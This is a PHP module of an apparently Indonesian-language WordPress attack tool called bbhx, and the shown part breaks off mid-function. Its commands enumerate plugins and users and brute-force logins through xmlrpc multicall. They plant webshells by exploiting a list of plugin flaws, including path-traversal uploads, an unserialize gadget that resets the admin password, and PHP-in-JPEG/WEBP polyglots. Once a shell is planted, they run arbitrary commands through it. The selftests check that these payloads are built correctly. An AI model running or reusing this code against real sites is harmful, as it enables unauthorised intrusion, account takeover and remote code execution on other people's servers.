<?php
/**
 * bbhx — commands
 * action CLI: scan, vuln, enum, brute, shell, cmd, exploit, selftest
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ commands
function cmd_scan(Http $h, array $opts) {
    head('RECON');
    $wp = detect_wordpress($h);
    record('target', $h->base);
    if (!$wp['is_wp']) warn('indikasi kuat bukan WordPress? (tetap lanjut)');
    if ($wp['version']) ok('WordPress ' . $wp['version'] . ' (deteksi: ' . $wp['version_src'] . ')');
    else info('versi WP tidak ketemu dari generator/feed/readme');
    if ($wp['login']) ok('wp-login.php ada'); else warn('wp-login.php tidak ketemu');

    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    record('plugins', $plugins);
    head('PLUGINS (' . count($plugins) . ')');
    foreach ($plugins as $s => $p) dim(sprintf('%-30s %s', $s, $p['version'] ?: '?'));

    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $themes = enum_themes($h, $home);
    record('themes', $themes);
    head('THEMES (' . count($themes) . ')');
    foreach ($themes as $t => $p) dim(sprintf('%-30s %s', $t, $p['version'] ?: '?'));

    $users = enum_users($h);
    record('users', $users);
    head('USERS (' . count($users) . ')');
    foreach ($users as $u => $p) dim(sprintf('%-20s %s', $u, $p['source']));
    if (!$users) warn('user tidak ketemu (wp-json ditutup & author archive tidak redirect?)');

    $uploads = find_uploads($h, $home);
    record('uploads', $uploads);
    head('UPLOADS');
    if ($uploads['code'] === 200) ok($uploads['url'] . ($uploads['listing'] ? ' (directory listing ON)' : ''));
    else warn('folder uploads tidak bisa diakses langsung (code ' . $uploads['code'] . ')');

    $misc = misc_checks($h);
    record('checks', $misc);
    head('CHECKS UMUM');
    if ($misc['xmlrpc']) ok('xmlrpc.php aktif (brute via multicall bisa)'); else dim('xmlrpc.php mati');
    if ($misc['wp_json']) ok('wp-json REST API aktif'); else dim('wp-json mati / diblok');
    if ($misc['debug_log']) ok('wp-content/debug.log bocor'); else dim('debug.log aman');
    if ($misc['config_backups']) ok('backup wp-config bocor: ' . implode(', ', $misc['config_backups']));
    else dim('backup wp-config aman');

    $hits = vuln_hits($plugins, $wp['version']);
    record('vulns', $hits);
    head('VULN HITS (' . count($hits) . ')');
    if (!$hits) ok('tidak ada kecocokan di DB bawaan');
    foreach ($hits as $v) {
        $cve = !empty($v['cve']) ? ' [' . $v['cve'] . ']' : '';
        say(col('[x]', 'm'), $v['target'] . $cve . ' — ' . $v['title'], 'y');
    }

    head('NEXT STEP');
    dim('php bbhx.php -u ' . $h->base . ' shell -U admin -P admin123');
    dim('php bbhx.php -u ' . $h->base . ' brute -U admin');
    dim('php bbhx.php -u ' . $h->base . ' cmd --cmd "whoami"');

    return ['wp' => $wp, 'plugins' => $plugins, 'themes' => $themes, 'users' => $users, 'uploads' => $uploads, 'misc' => $misc];
}

function cmd_vuln(Http $h, array $opts) {
    head('VULN SCAN');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    $users = enum_users($h);
    $misc = misc_checks($h);
    record('target', $h->base);
    record('wp_version', $wp['version']);
    record('plugins', $plugins);
    record('users', $users);
    record('checks', $misc);
    info('plugins terdeteksi: ' . count($plugins) . ' | users: ' . count($users));

    $hits = vuln_hits($plugins, $wp['version']);
    record('vuln_hits', $hits);
    head('HIT DB BAWAN (' . count($hits) . ')');
    if (!$hits) ok('bersih terhadap DB bawaan (bukan berarti aman)');
    foreach ($hits as $v) {
        $cve = !empty($v['cve']) ? ' [' . $v['cve'] . ']' : '';
        say(col('[x]', 'm'), sprintf('%s%s — %s (%s)', $v['target'], $cve, $v['title'], $v['type']), 'y');
        if (!empty($v['unknown_version'])) dim('   versi plugin tidak diketahui -> cek readme.txt-nya manual');
    }

    head('TEMUAN UMUM');
    if ($misc['xmlrpc']) ok('xmlrpc.php aktif'); else dim('xmlrpc.php mati');
    if ($misc['wp_json']) ok('wp-json aktif'); else dim('wp-json mati');
    if (!empty($misc['rest_batch'])) dim('REST batch endpoint aktif (/batch/v1) — core 6.9.0-6.9.4 / 7.0.0-7.0.1 = wp2shell');
    if (count($users)) ok('user enumeration: ' . implode(', ', array_keys($users))); else dim('user enumeration: tidak bisa');
    if ($misc['debug_log']) ok('debug.log bocor'); else dim('debug.log aman');
    if ($misc['config_backups']) ok('backup config: ' . implode(', ', $misc['config_backups'])); else dim('backup config: aman');
    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);
}

function cmd_enum(Http $h, array $opts) {
    head('ENUM');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    record('target', $h->base);
    record('wp', $wp);
    if ($wp['version']) ok('WP ' . $wp['version']); else warn('versi WP: ?');

    $plugins = enum_plugins($h, $home);
    record('plugins', $plugins);
    head('PLUGINS');
    if (!$plugins) warn('tidak ada plugin ketemu');
    foreach ($plugins as $s => $p) {
        say(col('  ' . $s, 'w'), str_pad((string) ($p['version'] ?: '?'), 14) . ' [' . $p['source'] . ']' . ($p['readme'] ? '' : ' (readme: -)'), 'br');
    }
    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $themes = enum_themes($h, $home);
    record('themes', $themes);
    head('THEMES');
    foreach ($themes as $t => $p) say(col('  ' . $t, 'w'), (string) ($p['version'] ?: '?'), 'br');

    $users = enum_users($h);
    record('users', $users);
    head('USERS');
    foreach ($users as $u => $p) say(col('  ' . $u, 'w'), ($p['name'] !== '' ? $p['name'] . ' — ' : '') . $p['source'], 'br');
    if (!$users) warn('users: tidak ketemu');

    $uploads = find_uploads($h, $home);
    record('uploads', $uploads);
    head('UPLOADS');
    if ($uploads['code'] === 200) ok($uploads['url'] . ' (code 200' . ($uploads['listing'] ? ', listing ON' : '') . ')');
    else warn($uploads['url'] . ' (code ' . $uploads['code'] . ', directory listing tidak dicek)');
    foreach ($uploads['paths'] as $p) dim('media path: ' . $p);
}

function cmd_brute(Http $h, array $opts) {
    $users = $opts['users'] ?: ['admin'];
    $passes = $opts['pass'] ?: common_passwords();
    $combos = [];
    foreach ($users as $u) foreach ($passes as $p) $combos[] = [$u, $p];
    head('BRUTE FORCE (' . count($users) . ' user x ' . count($passes) . ' pass = ' . count($combos) . ' kombinasi)');
    $x = $h->request($h->u('/xmlrpc.php'));
    $useXml = ($x['code'] === 200 || $x['code'] === 405 || has($x['body'], 'XML-RPC'));
    record('method', $useXml ? 'xmlrpc multicall' : 'wp-login.php');
    info('metode: ' . ($useXml ? 'xmlrpc.php multicall' : 'wp-login.php (xmlrpc mati/diblok)'));
    $found = $useXml ? brute_xmlrpc($h, $combos) : brute_login($h, $combos);
    record('brute_hits', $found);
    head('HASIL');
    if (!$found) bad('tidak ada kombinasi yang cocok');
    foreach ($found as $f) {
        ok($f['user'] . ' : ' . $f['pass']);
        dim('   -> php bbhx.php -u ' . $h->base . ' shell -U ' . $f['user'] . ' -P ' . $f['pass']);
    }
}

function gather_recon(Http $h) {
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    return [
        'wp'      => $wp,
        'plugins' => enum_plugins($h, $home),
        'themes'  => enum_themes($h, $home),
        'uploads' => find_uploads($h, $home),
        'users'   => enum_users($h),
    ];
}

function cmd_shell(Http $h, array $opts) {
    head('BBHX — cari webshell');
    record('target', $h->base);
    $recon = gather_recon($h);
    $shell = acquire_shell($h, $opts, $recon);
    if (!$shell) {
        bad('shell belum dapat');
        dim('butuh: plugin vulnerable (wp-file-manager / simple-file-list / revslider / wp-symposium / pro-elements / elementor-pro / forminator / ninja-forms-uploads / activitypub / gravityforms / wp-rocket / acf-extended / the-events-calendar) ATAU kredensial (-U/-P)');
        record('shell', null);
        exit(1);
    }
    head('SHELL OK');
    ok($shell['url']);
    say(col('   type : ', 'br'), $shell['type'], 'w');
    if (!empty($shell['user'])) say(col('   user : ', 'br'), $shell['user'], 'w');
    dim('pakai: ' . $shell['url'] . '?bbhx=<command>');
    dim('atau : php bbhx.php -u ' . $h->base . ' cmd --cmd "whoami"');
    record('shell', $shell);
}

function cmd_cmd(Http $h, array $opts) {
    global $G;
    if ($opts['cmd'] === null || $opts['cmd'] === '') { bad('pakai --cmd "<command>"'); exit(1); }
    $shellUrl = $opts['shell_url'];
    if (!$shellUrl) {
        $st = load_state($h->base);
        $shellUrl = $st['shell']['url'] ?? null;
        if ($shellUrl && !verify_shell($h, $shellUrl)) $shellUrl = null;
    }
    if (!$shellUrl) {
        warn('belum ada shell -> cari dulu...');
        $recon = gather_recon($h);
        $shell = acquire_shell($h, $opts, $recon);
        if (!$shell) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); exit(1); }
        $shellUrl = $shell['url'];
    }
    head('CMD: ' . $opts['cmd']);
    info('via ' . $shellUrl);
    $r = $h->request($shellUrl . (has($shellUrl, '?') ? '&' : '?') . 'bbhx=' . urlencode($opts['cmd']));
    if ($r['code'] !== 200) bad('shell merespons code ' . $r['code']);
    if (!$G['json']) fwrite(STDOUT, rtrim($r['body']) . PHP_EOL);
    record('cmd', ['cmd' => $opts['cmd'], 'shell' => $shellUrl, 'output' => $r['body']]);
}

function cmd_exploit(Http $h, array $opts) {
    $recon = cmd_scan($h, $opts);
    head('AUTO SHELL');
    $shell = acquire_shell($h, $opts, $recon);
    if (!$shell) { bad('shell belum dapat'); record('shell', null); exit(1); }
    head('SHELL OK');
    ok($shell['url'] . '  [' . $shell['type'] . ']');
    dim('pakai: ' . $shell['url'] . '?bbhx=<command>');
    record('shell', $shell);
}

function cmd_selftest() {
    head('SELFTEST');
    // 1) version compare
    $a = version_compare('6.8', '6.8', '<=') && version_compare('6.9', '6.8', '>') && version_compare('2.4.1', '2.4', '>');
    $a ? ok('version_compare OK') : bad('version_compare SALAH');
    // 2) xmlrpc build + parse
    $xml = build_multicall([['admin', 'p@ss<w> & co'], ['b', 'c']]);
    $okBuild = has($xml, 'system.multicall') && has($xml, 'p@ss&lt;w&gt;');
    $okBuild ? ok('build_multicall OK') : bad('build_multicall');
    $fixture = '<?xml version="1.0"?><methodResponse><params><param><value><array><data>'
        . '<value><struct><member><name>isAdmin</name><value><boolean>1</boolean></value></member></struct></value>'
        . '<value><struct><member><name>faultCode</name><value><int>403</int></value></member>'
        . '<member><name>faultString</name><value><string>Incorrect username or password.</string></value></member></struct></value>'
        . '</data></array></value></param></params></methodResponse>';
    $res = parse_multicall($fixture);
    $okParse = is_array($res) && count($res) === 2 && $res[0]['ok'] === true && $res[1]['ok'] === false;
    $okParse ? ok('parse_multicall OK') : bad('parse_multicall: ' . var_export($res, true));
    // 3) shell code lint
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_shell.php';
    file_put_contents($f, shell_code());
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f) . ' 2>&1', $o1, $rc1);
    $rc1 === 0 ? ok('shell_code lint OK') : bad('shell_code lint: ' . implode("\n", $o1));
    // 4) editor snippet lint
    $f2 = $f . '2';
    file_put_contents($f2, "<?php echo 1; ?>" . editor_snippet());
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f2) . ' 2>&1', $o2, $rc2);
    $rc2 === 0 ? ok('editor_snippet lint OK') : bad('editor_snippet lint: ' . implode("\n", $o2));
    // 5) manual zip
    $zp = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest.zip';
    zip_store_manual($zp, [['a/b.txt', 'hello']]);
    (is_file($zp) && filesize($zp) > 40) ? ok('manual zip OK (' . filesize($zp) . ' bytes)') : bad('manual zip');
    // 6) plugin zip + lint isi plugin (header + shell code)
    $pz = plugin_zip_file();
    $okZip = is_file($pz) && filesize($pz) > 100 && class_exists('ZipArchive');
    if ($okZip) {
        $z = new ZipArchive();
        $okZip = ($z->open($pz) === true);
        $main = $okZip ? $z->getFromName('bbhxshell/bbhxshell.php') : false;
        if ($okZip) $z->close();
        if ($main !== false) {
            $f3 = $f . '3';
            file_put_contents($f3, $main);
            exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f3) . ' 2>&1', $o3, $rc3);
            $okZip = ($rc3 === 0);
            if ($rc3 !== 0) bad('plugin_zip_file lint: ' . implode("\n", $o3));
        } else { $okZip = false; }
    }
    $okZip ? ok('plugin_zip_file OK (' . filesize($pz) . ' bytes, lint bersih)') : bad('plugin_zip_file');
    // 7) revslider zip: cuma 1 entry revslider/<shell>
    $rz = revslider_zip_file('bbhx.php');
    $okRz = $rz && is_file($rz);
    if ($okRz) {
        $z = new ZipArchive();
        $okRz = ($z->open($rz) === true);
        $names = [];
        if ($okRz) { for ($i = 0; $i < $z->numFiles; $i++) $names[] = $z->getNameIndex($i); $z->close(); }
        $okRz = (count($names) === 1 && $names[0] === 'revslider/bbhx.php');
        if (!$okRz) bad('revslider_zip_file isi: ' . implode(', ', $names));
    }
    $okRz ? ok('revslider_zip_file OK (' . filesize($rz) . ' bytes)') : bad('revslider_zip_file');
    // 8) vuln_db <-> probe slug + matching versi
    $dbSlugs = array_column(vuln_db()['plugins'], 'slug');
    $missing = array_diff($dbSlugs, probe_plugin_slugs());
    $hits = vuln_hits([
        'wp-file-manager'  => ['version' => '6.8'],
        'simple-file-list' => ['version' => '4.2.2'],
        'revslider'        => ['version' => '3.0.95'],
        'wp-symposium'     => ['version' => '14.11'],
        'pro-elements'     => ['version' => '4.2.1'],
        'elementor-pro'    => ['version' => '4.2.1'],
        'forminator'       => ['version' => '1.56.1'],
        'ninja-forms-uploads' => ['version' => '3.3.26'],
        'acf-extended'     => ['version' => '0.9.1.1'],
        'the-events-calendar' => ['version' => '6.17.3'],
        'activitypub'      => ['version' => '9.4.3'],
        'gravityforms'     => ['version' => '3.2.1'],
        'wp-rocket'        => ['version' => '3.24.1'],
    ], null);
    $notHit = array_diff($dbSlugs, array_column($hits, 'slug'));
    ($missing || $notHit) ? bad('vuln_db/probe: missing=' . implode(',', $missing) . ' nothit=' . implode(',', $notHit))
        : ok('vuln_db + probe slug sinkron (' . count($dbSlugs) . ' plugin)');
    // 9) pro-elements/elementor-pro: 4.2.1 kena, patched tidak kena
    $peSlugs = array_column(vuln_hits(['pro-elements' => ['version' => '4.2.1'], 'elementor-pro' => ['version' => '4.2.1']], null), 'slug');
    $peSafe = vuln_hits(['pro-elements' => ['version' => '4.2.2'], 'elementor-pro' => ['version' => '4.4.2']], null);
    (in_array('pro-elements', $peSlugs) && in_array('elementor-pro', $peSlugs) && empty($peSafe))
        ? ok('vuln: pro-elements/elementor-pro 4.2.1 kena, 4.2.2/4.4.2 tidak (patched)')
        : bad('vuln: pro-elements/elementor-pro matching versi salah');
    // 9b) forminator: 1.56.1 kena, 1.56.2 patched
    $fmHits = array_column(vuln_hits(['forminator' => ['version' => '1.56.1']], null), 'slug');
    $fmSafe = vuln_hits(['forminator' => ['version' => '1.56.2']], null);
    (in_array('forminator', $fmHits) && empty($fmSafe))
        ? ok('vuln: forminator 1.56.1 kena, 1.56.2 tidak (patched)')
        : bad('vuln: forminator matching versi salah');
    // 10) bbhx_attr / bbhx_has_attr / pe_parse_forms
    $fixture = '<form class="elementor-form" method="post">'
        . '<input type="hidden" name="post_id" value="12"/>'
        . '<input type="hidden" name="form_id" value="ee55ff66"/>'
        . '<input type="hidden" name="queried_id" value="12"/>'
        . '<input type="email" name="form_fields[email]" required="required" value="">'
        . '<input type="text" name="form_fields[name]" required="required" value="">'
        . '<input type="text" name="form_fields[hp]" style="display:none !important;" value="">'
        . '<input type="file" name="form_fields[file][]" id="form-field-file" class="elementor-field elementor-upload-field" multiple="multiple">'
        . '</form>'
        . '<form class="elementor-form" method="post">'
        . '<input type="hidden" name="post_id" value="13"/>'
        . '<input type="hidden" name="form_id" value="abc123"/>'
        . '<input type="file" name="form_fields[doc]" required="required">'
        . '</form>';
    $parsed = pe_parse_forms($fixture, 'http://x/?p=12');
    $okA = count($parsed) === 2
        && ($parsed[0]['field'] ?? '') === 'file' && empty($parsed[0]['upload_required'])
        && ($parsed[0]['post_id'] ?? '') === '12' && ($parsed[0]['form_id'] ?? '') === 'ee55ff66'
        && ($parsed[0]['post']['action'] ?? '') === 'elementor_pro_forms_send_form'
        && ($parsed[0]['post']['queried_id'] ?? '') === '12'
        && ($parsed[0]['post']['form_fields[email]'] ?? '') === 'bbhx@example.com'
        && ($parsed[0]['post']['form_fields[name]'] ?? '') === 'bbhx'
        && !isset($parsed[0]['post']['form_fields[hp]'])
        && ($parsed[1]['upload_required'] ?? false) === true;
    $okA ? ok('pe_parse_forms OK (2 form, honeypot di-skip, required ke-flag)') : bad('pe_parse_forms: ' . json_encode($parsed));
    // 10b) forminator_parse_forms: form_id, upload, carrier Select, required dummy, honeypot skip
    $fmHtml = '<form id="forminator-module-77" class="forminator-ui forminator-custom-form" data-form-id="77">'
        . '<input type="file" name="upload-1" class="forminator-input-file">'
        . '<select name="select-1" data-required="true"><option value="a">A</option><option value="b" selected>B</option></select>'
        . '<input type="text" name="text-1" data-required="true" value="">'
        . '<input type="email" name="email-1" data-required="true" value="">'
        . '<input type="text" name="input_3" value="">'
        . '<input type="hidden" name="forminator_nonce" value="abc123">'
        . '<input type="hidden" name="form_id" value="77">'
        . '<input type="hidden" name="form_type" value="default">'
        . '<input type="hidden" name="render_id" value="0">'
        . '<input type="hidden" name="action" value="forminator_submit_form_custom-forms">'
        . '</form>';
    $fmp = forminator_parse_forms($fmHtml, 'http://x/fm');
    $okFm = count($fmp) === 1
        && ($fmp[0]['form_id'] ?? '') === '77'
        && ($fmp[0]['carrier'] ?? '') === 'select-1'
        && ($fmp[0]['uploads'] ?? []) === ['upload-1']
        && ($fmp[0]['nonce'] ?? '') === 'abc123'
        && ($fmp[0]['values']['select-1'] ?? '') === 'b'
        && ($fmp[0]['values']['text-1'] ?? '') === 'bbhx'
        && ($fmp[0]['values']['email-1'] ?? '') === 'bbhx@example.com'
        && !isset($fmp[0]['values']['input_3']);
    $okFm ? ok('forminator_parse_forms OK (carrier select-1, required keisi, honeypot di-skip)')
          : bad('forminator_parse_forms: ' . json_encode($fmp));
    // 10c) ninja-forms-uploads: matching versi + parser nonce + vektor per versi
    $nfuHits = array_column(vuln_hits(['ninja-forms-uploads' => ['version' => '3.3.26']], null), 'slug');
    $nfuSafe = vuln_hits(['ninja-forms-uploads' => ['version' => '3.3.27']], null);
    $nfuSafe2 = vuln_hits(['ninja-forms-uploads' => ['version' => '3.3.37']], null);
    (in_array('ninja-forms-uploads', $nfuHits) && empty($nfuSafe) && empty($nfuSafe2))
        ? ok('vuln: ninja-forms-uploads 3.3.26 kena, 3.3.27/3.3.37 tidak (patched)')
        : bad('vuln: ninja-forms-uploads matching versi salah');
    $v24 = nfu_vectors('3.3.24', 'bbhx');
    $v25 = nfu_vectors('3.3.25', 'bbhx');
    $v26 = nfu_vectors('3.3.26', 'bbhx');
    $v27 = nfu_vectors('3.3.27', 'bbhx');
    $okNfu = nfu_parse_nonce('{"success":true,"data":{"nonce":"9d66dd4ba0","nonce_expiry":1798690074}}') === '9d66dd4ba0'
        && nfu_parse_nonce('{"success":false,"data":[]}') === ''
        && nfu_parse_nonce('0') === ''
        && count($v24) === 2 && ($v24[0]['dest'] ?? '') === '../../../bbhx.php' && ($v24[0]['url'] ?? '') === '/wp-content/bbhx.php'
        && count($v25) === 2 && ($v25[0]['dest'] ?? '') === 'bbhx.phtml'
        && count($v26) === 1 && ($v26[0]['dest'] ?? '') === 'bbhx.pht' && has($v26[0]['url'], '/ninja-forms/tmp/bbhx.pht')
        && empty($v27);
    $okNfu ? ok('nfu_parse_nonce + nfu_vectors OK (3.3.24 traversal .php, 3.3.25 .phtml, 3.3.26 .pht, 3.3.27 kosong)')
           : bad('nfu helpers: nonce/vectors salah ' . json_encode([$v24, $v25, $v26, $v27]));
    // 10d) acf-extended: matching versi + parser nonce dari acf.data
    $acfeHits = array_column(vuln_hits(['acf-extended' => ['version' => '0.9.1.1']], null), 'slug');
    $acfeSafe = vuln_hits(['acf-extended' => ['version' => '0.9.2']], null);
    $acfeSafe2 = vuln_hits(['acf-extended' => ['version' => '0.9.3']], null);
    (in_array('acf-extended', $acfeHits) && empty($acfeSafe) && empty($acfeSafe2))
        ? ok('vuln: acf-extended 0.9.1.1 kena, 0.9.2/0.9.3 tidak (patched)')
        : bad('vuln: acf-extended matching versi salah');
    $acfeSample = 'acf.data = {"admin_url":"http:\/\/x\/wp-admin\/","ajaxurl":"http:\/\/x\/wp-admin\/admin-ajax.php","nonce":"0edc65e5a2","acf_version":"6.8.13.1","wp_version":"7.2"};';
    $an = acfe_parse_nonce($acfeSample);
    $okAcfe = is_array($an) && ($an['nonce'] ?? '') === '0edc65e5a2' && ($an['acf_version'] ?? '') === '6.8.13.1'
        && acfe_parse_nonce('<script>var x = {"nonce":"deadbeef01"};</script>') === null
        && acfe_parse_nonce('') === null;
    $okAcfe ? ok('acfe_parse_nonce OK (nonce+acf_version dari acf.data; nonce lain di halaman non-ACF di-skip)')
            : bad('acfe_parse_nonce salah: ' . json_encode($an));
    // 10e) the-events-calendar: matching versi + builder payload (gadget object + callable plain-array)
    $tecHits = array_column(vuln_hits(['the-events-calendar' => ['version' => '6.17.3']], null), 'slug');
    $tecSafe = vuln_hits(['the-events-calendar' => ['version' => '6.17.3.1']], null);
    $tecSafe2 = vuln_hits(['the-events-calendar' => ['version' => '6.17.4.1']], null);
    (in_array('the-events-calendar', $tecHits) && empty($tecSafe) && empty($tecSafe2))
        ? ok('vuln: the-events-calendar 6.17.3 kena, 6.17.3.1/6.17.4.1 tidak (patched)')
        : bad('vuln: the-events-calendar matching versi salah');
    $tecObj = tec_widget_instance('object', ['callback' => 'wp_update_user', 'ids' => [['ID' => 1, 'user_pass' => 'x']]]);
    $tecCal = tec_widget_instance('callable', ['classes' => ['ID' => true, 'user_pass' => true, 'zz' => 'wp_update_user']]);
    $okTecObj = starts_with($tecObj, 'a:2:{i:0;O:') && has($tecObj, 'i:1;X}')
        && has($tecObj, tec_gadget_class()) && has($tecObj, 's:8:"callback";s:14:"wp_update_user";')
        && has($tecObj, 's:2:"ID";i:1;');
    $okTecCal = unserialize($tecCal) === ['classes' => ['ID' => true, 'user_pass' => true, 'zz' => 'wp_update_user']];
    ($okTecObj && $okTecCal)
        ? ok('tec_widget_instance OK (gadget object ekor-invalid + callable plain-array wp_update_user)')
        : bad('tec_widget_instance salah: ' . json_encode([$tecObj, $tecCal]));
    // 10f) activitypub: matching versi + polyglot payload + lint router + URL cache ekspektasi
    $apHits = array_column(vuln_hits(['activitypub' => ['version' => '9.4.3']], null), 'slug');
    $apSafe = vuln_hits(['activitypub' => ['version' => '9.4.4']], null);
    $apSafe2 = vuln_hits(['activitypub' => ['version' => '9.5.0']], null);
    (in_array('activitypub', $apHits) && empty($apSafe) && empty($apSafe2))
        ? ok('vuln: activitypub 9.4.3 kena, 9.4.4/9.5.0 tidak (patched)')
        : bad('vuln: activitypub matching versi salah');
    $apPoly = ap_polyglot();
    $apRtr = ap_router_file();
    $o4 = []; $rc4 = 1;
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($apRtr) . ' 2>&1', $o4, $rc4);
    $apU = ap_expected_urls('http://x.test/wp-content/uploads', 'http://1.2.3.4:8080/p/251');
    $okApPoly = starts_with($apPoly, 'RIFF') && has($apPoly, 'WEBP') && has($apPoly, '<?php') && has($apPoly, 'bbhx');
    $okApUrl = ($apU['php'] ?? '') === 'http://x.test/wp-content/uploads/activitypub/emoji/1.2.3.4/' . md5('/p/251') . '.php'
        && ($apU['webp'] ?? '') !== ($apU['php'] ?? '');
    $okApImg = ap_parse_cached_img('<img src="http://c.test/wp-content/uploads/activitypub/emoji/h/abc.php" alt="x" title="x" class="emoji" width="20" height="20" draggable="false" />', 'http://r.test/p/251')
        === 'http://c.test/wp-content/uploads/activitypub/emoji/h/abc.php';
    @unlink($apRtr);
    (($okApPoly && $rc4 === 0 && $okApUrl && $okApImg)
        ? ok('activitypub payload/router OK (polyglot RIFF+PHP, router lint bersih, URL cache md5(path), parse img emoji)')
        : bad('activitypub helpers: poly=' . var_export($okApPoly, true) . ' lint=' . $rc4 . ' url=' . var_export($okApUrl, true) . ' img=' . var_export($okApImg, true)));
    // 10g) gravityforms: matching versi + state hash + parse form + filter rung + parse respons async
    $gfHits = array_column(vuln_hits(['gravityforms' => ['version' => '3.2.1']], null), 'slug');
    $gfSafe = vuln_hits(['gravityforms' => ['version' => '3.2.2']], null);
    $gfSafe2 = vuln_hits(['gravityforms' => ['version' => '3.3.0']], null);
    (in_array('gravityforms', $gfHits) && empty($gfSafe) && empty($gfSafe2))
        ? ok('vuln: gravityforms 3.2.1 kena, 3.2.2/3.3.0 tidak (hardening gate)')
        : bad('vuln: gravityforms matching versi salah');
    $gfStateJson = json_encode(['form_id' => '7d991c557974487d4a9e6994dac13eec', 'url' => ['aaa', 'bbb'], 'form_id2' => 'x']);
    $gfState = base64_encode(json_encode([$gfStateJson, 'sig123', 1798728597]));
    (gf_state_hash($gfState) === '7d991c557974487d4a9e6994dac13eec' && gf_state_hash('') === '' && gf_state_hash('!!!') === '')
        ? ok('gf_state_hash OK (base64 JSON -> hash direktori form)')
        : bad('gf_state_hash: ' . var_export(gf_state_hash($gfState), true));
    $gfHtml = "<form method='post' enctype='multipart/form-data' id='gform_1' action='/?page_id=17' data-formid='1' novalidate>"
        . "<input type='hidden' name='state_1' value='" . $gfState . "' />"
        . "<input name='input_1' id='input_1_1' type='file' class='' />"
        . "<input name='input_2' id='input_1_2' type='text' value='' aria-required=\"true\" />"
        . "<span class='gform_fileupload_rules'>Accepted file types: jpg, Max. file size: 40 MB.</span>"
        . "<input type='submit' name='gform_submit' value='1' /></form>";
    $gfc = gf_parse_forms($gfHtml, 'http://x/?page_id=17');
    $okGfParse = count($gfc) === 1
        && ($gfc[0]['form_id'] ?? '') === '1'
        && ($gfc[0]['field_id'] ?? 0) === 1
        && ($gfc[0]['action'] ?? '') === 'http://x/?page_id=17'
        && ($gfc[0]['values']['input_2'] ?? '') === 'bbhx'
        && ($gfc[0]['dir_hash'] ?? '') === '7d991c557974487d4a9e6994dac13eec'
        && ($gfc[0]['rules_allowed'] ?? []) === ['jpg']
        && ($gfc[0]['settings'] ?? null) === null;
    $okGfParse ? ok('gf_parse_forms OK (form_id, field file, action absolut, dummy required, state hash, rules jpg)')
        : bad('gf_parse_forms: ' . json_encode($gfc));
    $gfState2 = base64_encode(json_encode([json_encode(['form_id' => 'aaaabbbbccccdddd']), 'sig', 1]));
    $gfHtml2 = "<form method='post' id='gform_2' action='http://x/f' data-formid='2' novalidate>"
        . "<div id='gform_multifile_upload_2_3' data-settings='" . htmlspecialchars(json_encode([
            'url' => 'http://x/?gf_page=slug',
            'file_data_name' => 'file',
            'multipart_params' => ['form_id' => 2, 'field_id' => 3, '_gform_file_upload_nonce_2_3' => 'nn11'],
            'filters' => ['mime_types' => [['extensions' => '*']]],
            'gf_vars' => ['disallowed_extensions' => ['php']],
        ]), ENT_QUOTES) . "' class='gform_fileupload_multifile'></div>"
        . "<input type='hidden' name='state_2' value='" . $gfState2 . "' /></form>";
    $gfc3 = gf_parse_forms($gfHtml2, 'http://x/f');
    $okGfMf = count($gfc3) === 1
        && ($gfc3[0]['form_id'] ?? '') === '2'
        && ($gfc3[0]['field_id'] ?? 0) === 3
        && ($gfc3[0]['dir_hash'] ?? '') === 'aaaabbbbccccdddd'
        && (($gfc3[0]['settings']['url'] ?? '') === 'http://x/?gf_page=slug')
        && (($gfc3[0]['settings']['multipart_params']['_gform_file_upload_nonce_2_3'] ?? '') === 'nn11');
    $okGfMf ? ok('gf_parse_forms multifile OK (div plupload -> field_id 3, settings url+nonce, state hash)')
        : bad('gf_parse_forms multifile: ' . json_encode($gfc3));
    $gfRungs = gf_filter_rungs(gf_rungs(), $gfc[0]);
    $okGfRung = count($gfRungs) === 1 && ($gfRungs[0]['ext'] ?? '') === 'jpg';
    $gfSettings = ['url' => 'http://x/?gf_page=slug', 'multipart_params' => ['form_id' => 1, 'field_id' => 1, '_gform_file_upload_nonce_1_1' => 'n'], 'filters' => ['mime_types' => [['extensions' => '*']]], 'gf_vars' => ['disallowed_extensions' => ['php', 'phtml', 'phar']]];
    $gfc2 = $gfc[0];
    $gfc2['settings'] = $gfSettings;
    $gfc2['rules_allowed'] = null;
    $gfRungs2 = gf_filter_rungs(gf_rungs(), $gfc2);
    $exts2 = array_column($gfRungs2, 'ext');
    $okGfRung2 = !in_array('php', $exts2, true) && !in_array('phtml', $exts2, true) && in_array('jpg', $exts2, true) && in_array('pht', $exts2, true);
    (($okGfRung && $okGfRung2)
        ? ok('gf_filter_rungs OK (rules jpg -> 1 rung; data-settings disallowed php/phtml -> hilang, pht tetep)')
        : bad('gf_filter_rungs: ' . json_encode([$exts2])));
    $gfAsync = gf_parse_async_resp('{"status":"ok","data":{"temp_filename":"gf_1DnappcOKATtCAb8T13WJYqihzvKXgwJ.jpg","uploaded_filename":"x.jpg"}}');
    $gfAsyncBad = gf_parse_async_resp('{"status":"error","error":{"code":104,"message":"The uploaded file type is not allowed."}}');
    $gfPoly = gf_rung_content('jpg');
    $okGfAsync = ($gfAsync['ok'] ?? false) === true && ($gfAsync['temp'] ?? '') === 'gf_1DnappcOKATtCAb8T13WJYqihzvKXgwJ.jpg'
        && ($gfAsyncBad['ok'] ?? true) === false
        && starts_with($gfPoly, "\xFF\xD8") && has($gfPoly, '<?php') && has($gfPoly, 'bbhx');
    $okGfAsync ? ok('gf async parse + polyglot JPEG OK') : bad('gf async/polyglot: ' . json_encode([$gfAsync, $gfAsyncBad]));
